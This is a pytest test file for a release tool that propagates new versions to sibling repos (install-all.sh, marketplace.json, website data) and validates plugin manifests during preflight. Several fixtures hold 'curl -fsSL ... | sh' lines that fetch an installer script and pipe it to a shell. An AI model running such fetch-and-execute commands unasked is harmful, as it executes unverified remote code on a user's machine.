    ).stdout.strip()

    # Create .github sibling with the SHA already set
    _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            )
        },
    )

    # Mock _sibling_pr_merge

    calls: list[str] = []

    def mock_sibling_pr_merge(
        path: Path,
        branch: str,
        files: list[str],
        message: str,
        name: str,
        *,
        dry_run: bool,
    ) -> bool:
        calls.append(name)
        return True

    monkeypatch.setattr(release, "_sibling_pr_merge", mock_sibling_pr_merge)

    info = detect(root)
    _propagate_install_all(info, "0.2.0", dry_run=False)

    # Should not have called _sibling_pr_merge (SHA already current)
    assert len(calls) == 0


def test_propagate_install_all_skips_when_github_absent(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Absent .github sibling → skip loudly, do not abort the release.

    Phase 10a runs after the tag, PyPI publish, and GitHub release have
    already landed. In the workspace meta-repo layout the ``.github`` path
    is occupied by the meta-repo's own (non-git-root) folder, so it can
    never resolve as a propagation sibling. A ``ReleaseError`` here would
    report failure on an already-published release. The skip must return
    cleanly and tell the operator what did not happen.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # No .github sibling created — _resolve_sibling returns None.
    info = detect(root)

    # Must not raise.
    _propagate_install_all(info, "0.2.0", dry_run=False)

    out = capsys.readouterr().out
    assert "SKIPPED" in out
    assert "manual" in out.lower()
    assert "install-all.sh" in out
    # Names the repo and version so the operator knows what to fix.
    assert "proj" in out
    assert "v0.2.0" in out


def test_propagate_install_all_fails_when_install_all_missing(
    tmp_path: Path,
) -> None:
    """Present .github sibling but no install-all.sh → still a hard failure.

    A resolvable ``.github`` sibling that lacks ``install-all.sh`` is a
    genuine misconfiguration, distinct from the absent-sibling case, and
    must still abort loudly.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # .github sibling exists but has no install-all.sh inside it.
    _make_sibling(tmp_path, ".github", {"README.md": "# org profile\n"})

    info = detect(root)

    with pytest.raises(ReleaseError, match=r"install-all\.sh not found in \.github"):
        _propagate_install_all(info, "0.2.0", dry_run=False)


# --- Phase 10b: marketplace ---


def test_propagate_marketplace_updates_version(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Updates version and ref in marketplace.json."""
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    marketplace_data = {
        "plugins": [
            {
                "name": "proj",
                "version": "0.1.0",
                "source": {
                    "url": "https://github.com/punt-labs/proj.git",
                    "ref": "v0.1.0",
                },
            }
        ]
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(marketplace_data, indent=2)
            + "\n"
        },
    )

    # Mock _sibling_pr_merge

    calls: list[str] = []

    def mock_sibling_pr_merge(
        path: Path,
        branch: str,
        files: list[str],
        message: str,
        name: str,
        *,
        dry_run: bool,
    ) -> bool:
        calls.append(name)
        return True

    monkeypatch.setattr(release, "_sibling_pr_merge", mock_sibling_pr_merge)

    info = detect(root)
    _propagate_marketplace(info, "0.2.0", dry_run=False)

    # Verify marketplace.json was updated
    mp = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    data = json.loads(mp.read_text())
    assert data["plugins"][0]["version"] == "0.2.0"
    assert data["plugins"][0]["source"]["ref"] == "v0.2.0"
    assert len(calls) == 1


def _always_merges_sibling(
    path: Path,
    branch: str,
    files: list[str],
    message: str,
    name: str,
    *,
    dry_run: bool,
) -> bool:
    """A ``_sibling_pr_merge`` stand-in that reports every sibling PR merged.

    Used by tests that only care whether ``MarketplacePropagator`` found and
    rewrote the right entry, not whether the (separately tested) sibling-PR
    machinery ran.
    """
    return True


def test_propagate_marketplace_matches_by_marketplace_short_name(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Match marketplace entries by plugin short name even when neither the
    source URL nor the PyPI distribution name matches it.
    """
    root = _make_release_project(tmp_path)
    d = str(root)

    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "punt-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "rename plugin manifest"], cwd=d)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/punt-kit.git"],
        cwd=d,
    )

    marketplace_data = {
        "plugins": [
            {
                "name": "punt",
                "version": "0.1.0",
                "source": {
                    # Deliberately does not end in "/punt-kit" — the name
                    # candidate must carry the match on its own.
                    "url": "https://github.com/some-other-org/renamed-repo.git",
                    "ref": "v0.1.0",
                },
            }
        ]
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(marketplace_data, indent=2)
            + "\n"
        },
    )

    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    info = detect(root)
    _propagate_marketplace(info, "0.2.0", dry_run=False)

    mp = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    data = json.loads(mp.read_text())
    assert data["plugins"][0]["name"] == "punt"
    assert data["plugins"][0]["version"] == "0.2.0"
    assert data["plugins"][0]["source"]["ref"] == "v0.2.0"


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/punt-labs/proj.git",
        "https://github.com/punt-labs/proj",
    ],
)
def test_propagate_marketplace_matches_url_with_and_without_git_suffix(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, url: str
) -> None:
    """The trailing ``.git`` on the source URL is optional."""
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    marketplace_data = {
        "plugins": [
            {
                "name": "something-else",
                "version": "0.1.0",
                "source": {"url": url, "ref": "v0.1.0"},
            }
        ]
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(marketplace_data, indent=2)
            + "\n"
        },
    )

    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    info = detect(root)
    _propagate_marketplace(info, "0.2.0", dry_run=False)

    mp = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    data = json.loads(mp.read_text())
    assert data["plugins"][0]["version"] == "0.2.0"


def test_propagate_marketplace_fails_when_no_entry_matches_any_candidate(
    tmp_path: Path,
) -> None:
    """No matching name or url in marketplace.json — a hard failure.

    Plugin/hybrid releases require a marketplace entry; a silent no-op here
    is exactly the failure mode here (propagation runs, nothing lands).
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    marketplace_data = {
        "plugins": [
            {
                "name": "unrelated",
                "version": "0.1.0",
                "source": {
                    "url": "https://github.com/punt-labs/unrelated.git",
                    "ref": "v0.1.0",
                },
            }
        ]
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(marketplace_data, indent=2)
            + "\n"
        },
    )

    info = detect(root)
    with pytest.raises(ReleaseError, match="No marketplace entry for proj"):
        _propagate_marketplace(info, "0.2.0", dry_run=False)


def test_propagate_marketplace_skipped_for_cli_only(tmp_path: Path) -> None:
    """No-op for non-plugin projects."""
    root = tmp_path / "cli-proj"
    root.mkdir()
    _init_git_repo(root)

    (root / "pyproject.toml").write_text(
        '[project]\nname = "test"\nversion = "0.1.0"\n'
    )
    (root / "CHANGELOG.md").write_text("## [Unreleased]\n\n### Added\n\n- x\n")
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "init"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    assert not info.is_plugin

    # Should not raise even without claude-plugins sibling
    _propagate_marketplace(info, "0.2.0", dry_run=False)


def _merging_sibling_pr_merge(
    calls: list[tuple[str, list[str]]],
) -> object:
    """Build a _sibling_pr_merge mock that lands the change on sibling main.

    Committing the staged files mimics the squash merge so a later
    ``git log -1 -- install-all.sh`` sees the propagated commit.
    """

    def mock_sibling_pr_merge(
        path: Path,
        branch: str,
        files: list[str],
        message: str,
        name: str,
        *,
        dry_run: bool,
    ) -> bool:
        calls.append((name, list(files)))
        for f in files:
            _git(["add", f], cwd=str(path))
        _git(["commit", "-m", message], cwd=str(path))
        return True

    return mock_sibling_pr_merge


def test_propagate_install_all_pins_profile_to_merged_commit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Profile README pins the SHA of the merged install-all.sh commit.

    The SHA must be captured after the install-all.sh PR merges — a pin
    captured before points one commit behind and serves the previous
    installer on every release.
    """
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # Create .github sibling with install-all.sh AND profile/README.md
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                'curl -fsSL "$GH/proj/aabb001/install.sh" | sh\n'
            ),
            "profile/README.md": (
                "# Punt Labs\n\n"
                "```bash\n"
                "curl -fsSL https://raw.githubusercontent.com/"
                "punt-labs/.github/aabb002/install-all.sh | sh\n"
                "```\n"
            ),
        },
    )

    # SHA of the last install-all.sh commit BEFORE propagation
    pre_merge_sha = _get_install_all_short_sha(sibling)

    calls: list[tuple[str, list[str]]] = []
    monkeypatch.setattr(release, "_sibling_pr_merge", _merging_sibling_pr_merge(calls))

    info = detect(root)
    _propagate_install_all(info, "0.2.0", dry_run=False)

    # The profile pins the merged commit, not the pre-merge one
    merged_sha = _get_install_all_short_sha(sibling)
    assert merged_sha != pre_merge_sha
    readme = (tmp_path / ".github" / "profile" / "README.md").read_text()
    assert "aabb002" not in readme
    assert f".github/{merged_sha}/install-all.sh" in readme

    # Two sequential PRs: install-all.sh first, then the profile pin
    assert calls == [
        (".github", ["install-all.sh"]),
        (".github", ["profile/README.md"]),
    ]


def test_propagate_install_all_repairs_stale_profile(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A stale profile pin is repaired even when install-all.sh is current."""
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    install_sha = subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()

    # install-all.sh already current; profile pinned to a stale SHA
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            ),
            "profile/README.md": (
                "# Punt Labs\n\n"
                "curl -fsSL https://raw.githubusercontent.com/"
                "punt-labs/.github/aabb002/install-all.sh | sh\n"
            ),
        },
    )

    calls: list[tuple[str, list[str]]] = []
    monkeypatch.setattr(release, "_sibling_pr_merge", _merging_sibling_pr_merge(calls))

    info = detect(root)
    _propagate_install_all(info, "0.2.0", dry_run=False)

    # Only the profile PR is needed
    assert calls == [(".github", ["profile/README.md"])]
    current_sha = _get_install_all_short_sha(sibling)
    readme = (tmp_path / ".github" / "profile" / "README.md").read_text()
    assert f".github/{current_sha}/install-all.sh" in readme


def test_propagate_install_all_sync_profile_readme_git_log_failure_diagnoses(
    tmp_path: Path,
) -> None:
    """A failing `git log` against the sibling checkout (install-all.sh's
    last-touch commit) must diagnose, not leak a raw CalledProcessError.

    `_sync_profile_readme`'s git log call must not default to check=True
    with no surrounding message; a genuinely empty result (no commit has
    ever touched install-all.sh) is a distinct, already-handled case.
    """

    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"], cwd=d)

    install_sha = _git_out(["log", "-1", "--format=%h", "--", "install.sh"], cwd=d)

    # install-all.sh already current — the propagator falls straight through
    # to _sync_profile_readme, which is where the fault below fires.
    _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            ),
            "profile/README.md": "# Punt Labs\n\nno pin yet\n",
        },
    )

    info = detect(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "log", "-1", "--format=%h", "--", "install-all.sh"],
                response=CompletedProcessSpec(
                    returncode=128, stderr="fatal: bad revision 'HEAD'"
                ),
            )
        ]
    )

    def _unreachable_merge(*_args: object, **_kwargs: object) -> bool:
        raise AssertionError(
            "merge_sibling must not run — the git log call fails first"
        )

    with pytest.raises(
        ReleaseError, match="git log on sibling .* \\(install-all.sh\\) failed"
    ):
        InstallAllPropagator(info, ops=ops, skips=SkipRecorder(ops=ops)).run(
            "0.2.0", dry_run=False, merge_sibling=_unreachable_merge
        )


def _get_install_all_short_sha(sibling: Path) -> str:
    """Return the short SHA of the last commit touching install-all.sh."""
    return subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install-all.sh"],
        cwd=str(sibling),
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


# --- Phase 10d: website ---


def test_propagate_website_updates_version(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Updates version in projects.json."""
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    projects_data = [
        {"id": "proj", "version": "0.1.0", "githubUrl": ""},
        {"id": "other", "version": "1.0.0", "githubUrl": ""},
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects_data, indent=2) + "\n"},
    )

    # Mock _sibling_pr_merge

    calls: list[str] = []

    def mock_sibling_pr_merge(
        path: Path,
        branch: str,
        files: list[str],
        message: str,
        name: str,
        *,
        dry_run: bool,
    ) -> bool:
        calls.append(name)
        return True

    monkeypatch.setattr(release, "_sibling_pr_merge", mock_sibling_pr_merge)

    info = detect(root)
    _propagate_website(info, "0.2.0", dry_run=False)

    pj = tmp_path / "public-website" / "src" / "data" / "projects.json"
    data = json.loads(pj.read_text())
    assert data[0]["version"] == "0.2.0"
    assert data[1]["version"] == "1.0.0"  # unchanged
    assert len(calls) == 1


def test_propagate_website_skipped_when_missing(tmp_path: Path) -> None:
    """Graceful skip when public-website not present."""
    root = _make_release_project(tmp_path)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=str(root),
    )

    info = detect(root)
    # Should not raise
    _propagate_website(info, "0.2.0", dry_run=False)


# --- PhaseOrder.NUMBERS ---


# --- Propagation sibling validation and branch recovery ---


def test_validate_sibling_called_during_preflight(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Preflight validates sibling repos that would be used in propagation (91t).

    We use dry_run=True to skip quality gates, but sibling checks should still
    run because dirty siblings won't magically become clean by release time.
    """
    root = _make_release_project(tmp_path)

    # Create .github sibling with staged (dirty) changes
    sibling = _make_sibling(tmp_path, ".github", {"install-all.sh": "#!/bin/sh\n"})
    (sibling / "dirty.txt").write_text("dirty")
    _git(["add", "dirty.txt"], cwd=str(sibling))

    info = detect(root)

    with pytest.raises(ReleaseError, match=r"Sibling \.github has uncommitted changes"):
        _phase1_preflight(info, dry_run=True)


def test_validate_sibling_wrong_branch_during_preflight(
    tmp_path: Path,
) -> None:
    """Preflight fails if sibling is on stale propagation branch."""
    root = _make_release_project(tmp_path)

    sibling = _make_sibling(tmp_path, ".github", {"install-all.sh": "#!/bin/sh\n"})
    _git(["checkout", "-b", "propagate/v1.0.0-proj-github"], cwd=str(sibling))

    info = detect(root)

    with pytest.raises(
        ReleaseError,
        match=r"Sibling \.github is on branch 'propagate/v1\.0\.0-proj-github'",
    ):
        _phase1_preflight(info, dry_run=True)


def test_preflight_passes_with_clean_siblings(tmp_path: Path) -> None:
    """Preflight passes when siblings are clean and on main."""
    root = _make_release_project(tmp_path)

    # Create clean sibling on main
    _make_sibling(tmp_path, ".github", {"install-all.sh": "#!/bin/sh\n"})

    info = detect(root)
    # Should not raise
    _phase1_preflight(info, dry_run=True)


def test_sibling_pr_merge_returns_to_main(tmp_path: Path) -> None:
    """After a sibling merge, the sibling is back on main."""

    sibling = _make_sibling(tmp_path, "sib", {"file.txt": "v1"})

    # Modify a tracked file to create a diff
    (sibling / "file.txt").write_text("v2")

    # Mock _pr_merge to avoid real GitHub operations
    def fake_pr_merge(
        *,
        cwd: Path,
        branch: str,
        title: str,
        body: str = "",
        dry_run: bool = False,
    ) -> str:
        # Real _pr_merge checks out main after merge — simulate that
        _git(["checkout", "main"], cwd=str(cwd))
        return "abc1234"

    PrMerger(ops=_fault_ops()).merge_in_sibling(
        sibling,
        "test-branch",
        ["file.txt"],
        "test commit",
        "sib",
        dry_run=False,
        merge=fake_pr_merge,
    )

    # Verify we're back on main
    branch = subprocess.run(
        ["git", "branch", "--show-current"],
        cwd=str(sibling),
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert branch == "main"


def test_sibling_pr_merge_returns_to_main_on_failure(tmp_path: Path) -> None:
    """Sibling returns to main even when the merge fails."""

    sibling = _make_sibling(tmp_path, "sib", {"file.txt": "v1"})
    (sibling / "file.txt").write_text("v2")

    def failing_pr_merge(**kwargs: object) -> str:
        raise SystemExit(1)

    with pytest.raises(SystemExit):
        PrMerger(ops=_fault_ops()).merge_in_sibling(
            sibling,
            "test-branch",
            ["file.txt"],
            "test commit",
            "sib",
            dry_run=False,
            merge=failing_pr_merge,
        )

    # The critical assertion: sibling is back on main despite the failure
    branch = subprocess.run(
        ["git", "branch", "--show-current"],
        cwd=str(sibling),
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert branch == "main"


def test_sibling_pr_merge_wrapper_wires_skips_through(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, skips: SkipRecorder
) -> None:
    """The real ``_sibling_pr_merge`` wrapper threads ``_skips`` through.

    Every other SkipRecorder test constructs ``PrMerger(ops=ops,
    skips=skips)`` directly — none drives a secondary cleanup failure
    through the actual production wiring
    (``PrMerger(ops=_ops, skips=_skips)`` at ``_sibling_pr_merge``'s one
    call site). A future change that dropped or misdirected that one
    argument would not be caught by anything else in the suite.
    """

    sibling = _make_sibling(tmp_path, "sib", {"file.txt": "v1"})
    (sibling / "file.txt").write_text("v2")

    def failing_pr_merge(**kwargs: object) -> str:
        raise ReleaseError("required checks never passed")

    # Only the merge_in_sibling finally block's cleanup checkout uses this
    # exact argv — checkout_or_create checks out the feature branch, not
    # "main" — so the rule can't intercept an earlier, unrelated checkout.
    checkout_main_fails = FaultRule(
        match=["git", "checkout", "main"],
        response=CompletedProcessSpec(
            returncode=1, stderr="local changes would be overwritten"
        ),
    )

    monkeypatch.setattr(release, "_pr_merge", failing_pr_merge)
    monkeypatch.setattr(release, "_run", _fault_ops(rules=[checkout_main_fails]).run)

    with pytest.raises(ReleaseError, match="required checks never passed"):
        release._sibling_pr_merge(  # pyright: ignore[reportPrivateUsage]
            sibling,
            "test-branch",
            ["file.txt"],
            "test commit",
            "sib",
            dry_run=False,
        )

    (notice,) = skips.drain()
    assert "required checks never passed" in notice
    assert "local changes would be overwritten" in notice


def test_phase_names_cover_all_phases() -> None:
    """All 11 phases are mapped (plus aliases)."""
    phase_numbers = set(PhaseOrder.NUMBERS.values())
    assert phase_numbers == set(range(1, 12))


def test_phase_names_aliases() -> None:
    """Old name aliases resolve to correct phase numbers."""
    assert PhaseOrder.NUMBERS["release"] == 4  # alias for release-pr


# --- wy5: plugin script checks for pure plugin projects ---


def _make_pure_plugin_project(tmp_path: Path) -> Path:
    """Create a pure plugin project (no CLI commands, so not hybrid)."""
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    # pyproject.toml WITHOUT [project.scripts] → cli_commands=[]
    (root / "pyproject.toml").write_text(
        '[project]\nname = "test-pkg"\nversion = "0.1.0"\n'
    )

    src = root / "src" / "test_pkg"
    src.mkdir(parents=True)
    (src / "__init__.py").write_text('__version__ = "0.1.0"\n')

    plugin_dir = root / ".claude-plugin"
    plugin_dir.mkdir()
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )

    scripts_dir = root / "scripts"
    scripts_dir.mkdir()
    (scripts_dir / "release-plugin.sh").write_text(
        "#!/usr/bin/env bash\nset -euo pipefail\n"
        'git commit --allow-empty -m "chore: prepare plugin for release"\n'
    )
    (scripts_dir / "restore-dev-plugin.sh").write_text(
        "#!/usr/bin/env bash\nset -euo pipefail\n"
        'git commit --allow-empty -m "chore: restore dev plugin state"\n'
    )

    # No install.sh — pure plugins are installed via the `for plugin in` loop
    # in install-all.sh, not via curl of a standalone installer.

    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n"
        "## [Unreleased]\n\n"
        "### Added\n\n"
        "- New feature\n\n"
        "## [0.1.0] - 2026-01-01\n\n"
        "### Added\n\n"
        "- Initial release\n"
    )

    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    return root


def _make_language_none_plugin_project(tmp_path: Path) -> Path:
    """Create a marketplace-only plugin with no pyproject.toml at all.

    Unlike ``_make_pure_plugin_project`` (which still writes a
    ``pyproject.toml`` without ``[project.scripts]``, so ``info.language ==
    "python"`` and ``info.pyproject is not None``), this fixture leaves
    ``language`` and ``pyproject`` both unset — the precondition the
    plugin-only branch of ``_get_project_version`` actually guards on.
    """
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    plugin_dir = root / ".claude-plugin"
    plugin_dir.mkdir()
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )

    scripts_dir = root / "scripts"
    scripts_dir.mkdir()
    (scripts_dir / "release-plugin.sh").write_text(
        "#!/usr/bin/env bash\nset -euo pipefail\n"
        'git commit --allow-empty -m "chore: prepare plugin for release"\n'
    )
    (scripts_dir / "restore-dev-plugin.sh").write_text(
        "#!/usr/bin/env bash\nset -euo pipefail\n"
        'git commit --allow-empty -m "chore: restore dev plugin state"\n'
    )

    # No pyproject.toml, no package.json, no go.mod — detect() leaves
    # language=None. No install.sh — marketplace-only, same as
    # _make_pure_plugin_project.

    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n"
        "## [Unreleased]\n\n"
        "### Added\n\n"
        "- New feature\n\n"
        "## [0.1.0] - 2026-01-01\n\n"
        "### Added\n\n"
        "- Initial release\n"
    )

    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    return root


def test_pure_plugin_detected_correctly(tmp_path: Path) -> None:
    """Pure plugin has is_plugin=True but is_hybrid=False."""
    root = _make_pure_plugin_project(tmp_path)
    info = detect(root)
    assert info.is_plugin is True
    assert info.is_hybrid is False


def test_language_none_plugin_project_detected_correctly(tmp_path: Path) -> None:
    """Marketplace-only plugin has no pyproject.toml and no detected language."""
    root = _make_language_none_plugin_project(tmp_path)
    info = detect(root)
    assert info.is_plugin is True
    assert info.language is None
    assert info.pyproject is None


def test_preflight_checks_scripts_for_pure_plugin(tmp_path: Path) -> None:
    """Preflight validates release/restore scripts exist for pure plugins."""
    root = _make_pure_plugin_project(tmp_path)
    info = detect(root)

    # Should pass — scripts exist
    _phase1_preflight(info, dry_run=True)


def test_preflight_fails_missing_scripts_for_pure_plugin(tmp_path: Path) -> None:
    """Preflight fails for pure plugin with missing release scripts."""
    root = _make_pure_plugin_project(tmp_path)

    # Remove the release script
    (root / "scripts" / "release-plugin.sh").unlink()
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "remove script"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    with pytest.raises(
        ReleaseError, match=r"Missing release-plugin\.sh or restore-dev-plugin\.sh"
    ):
        _phase1_preflight(info, dry_run=False)


def _restore_dev_name(root: Path) -> None:
    """Commit the post-release restore a release makes after its tag."""
    plugin_json = root / ".claude-plugin" / "plugin.json"
    data = json.loads(plugin_json.read_text())
    data["name"] = "test-dev"
    plugin_json.write_text(json.dumps(data, indent=2) + "\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "restore dev plugin state"], cwd=str(root))


@pytest.mark.parametrize("dry_run", [False, True])
def test_preflight_fails_when_main_still_has_the_prod_plugin_name(
    tmp_path: Path, *, dry_run: bool
) -> None:
    """A manifest without -dev means the last release never restored main."""
    root = _make_pure_plugin_project(tmp_path)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.1.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "released state left on main"], cwd=d)
    _git(["push", "origin", "HEAD"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    with pytest.raises(ReleaseError, match=r"named 'test', not 'test-dev'"):
        _phase1_preflight(info, dry_run=dry_run)


def _commit_plugin_change(root: Path, message: str) -> None:
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", message], cwd=d)
    _git(["push", "origin", "HEAD"], cwd=d)
    _git(["fetch", "origin"], cwd=d)


def test_preflight_names_a_dev_command_main_lacks(tmp_path: Path) -> None:
    """The dev name alone is not the dev state: every command needs its twin."""
    root = _make_pure_plugin_project(tmp_path)
    commands = root / "commands"
    commands.mkdir()
    (commands / "audit.md").write_text("# audit\n")
    (commands / "init.md").write_text("# init\n")
    (commands / "init-dev.md").write_text("# init dev\n")
    _commit_plugin_change(root, "commands without every dev twin")

    with pytest.raises(ReleaseError, match=r"missing audit-dev\.md"):
        _phase1_preflight(detect(root), dry_run=True)


def test_preflight_accepts_a_name_only_plugin(tmp_path: Path) -> None:
    """lux and vox ship commands without -dev twins; the dev name is enough."""
    root = _make_pure_plugin_project(tmp_path)
    commands = root / "commands"
    commands.mkdir()
    (commands / "ping.md").write_text("# ping\n")
    (commands / "scene.show.md").write_text("# scene.show\n")
    _commit_plugin_change(root, "commands without dev twins")

    _phase1_preflight(detect(root), dry_run=True)


def test_preflight_names_a_nested_dev_command_main_lacks(tmp_path: Path) -> None:
    """The swap walks nested command directories; preflight does too."""
    root = _make_pure_plugin_project(tmp_path)
    nested = root / "commands" / "repo"
    nested.mkdir(parents=True)
    (root / "commands" / "audit.md").write_text("# audit\n")
    (root / "commands" / "audit-dev.md").write_text("# audit dev\n")
    (nested / "seed.md").write_text("# seed\n")
    _commit_plugin_change(root, "nested command without its twin")

    with pytest.raises(ReleaseError, match=r"missing repo/seed-dev\.md"):
        _phase1_preflight(detect(root), dry_run=True)


@pytest.mark.parametrize("name", [None, "", 5])
def test_preflight_reports_a_manifest_without_a_name(
    tmp_path: Path, name: object
) -> None:
    root = _make_pure_plugin_project(tmp_path)
    manifest = {"version": "0.1.0"} if name is None else {"name": name}
    (root / ".claude-plugin" / "plugin.json").write_text(json.dumps(manifest) + "\n")
    _commit_plugin_change(root, "manifest without a usable name")

    with pytest.raises(ReleaseError, match=r"plugin\.json has no name"):
        _phase1_preflight(detect(root), dry_run=True)


def test_preflight_refuses_two_plugin_manifests(tmp_path: Path) -> None:
    root = _make_pure_plugin_project(tmp_path)
    second = root / "plugin" / ".claude-plugin"
    second.mkdir(parents=True)
    (second / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}) + "\n"
    )
    _commit_plugin_change(root, "half-finished move to plugin/")

    with pytest.raises(ReleaseError, match="More than one plugin manifest"):
        _phase1_preflight(detect(root), dry_run=True)


# --- preflight out-of-band tag detection ---


def test_preflight_silent_with_no_prior_tags(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """No tags at all — nothing to compare, nothing to warn about."""
    root = _make_pure_plugin_project(tmp_path)
    info = detect(root)

    _phase1_preflight(info, dry_run=True)

    assert "WARNING" not in capsys.readouterr().out


def test_preflight_silent_when_prior_tag_is_clean(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A prior tag whose manifest is already prod-shaped is silent."""
    root = _make_pure_plugin_project(tmp_path)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test-pkg", "version": "0.1.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "swap to prod"], cwd=d)
    _git(["tag", "v0.1.0"], cwd=d)
    _restore_dev_name(root)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    _phase1_preflight(info, dry_run=True)

    assert "WARNING" not in capsys.readouterr().out


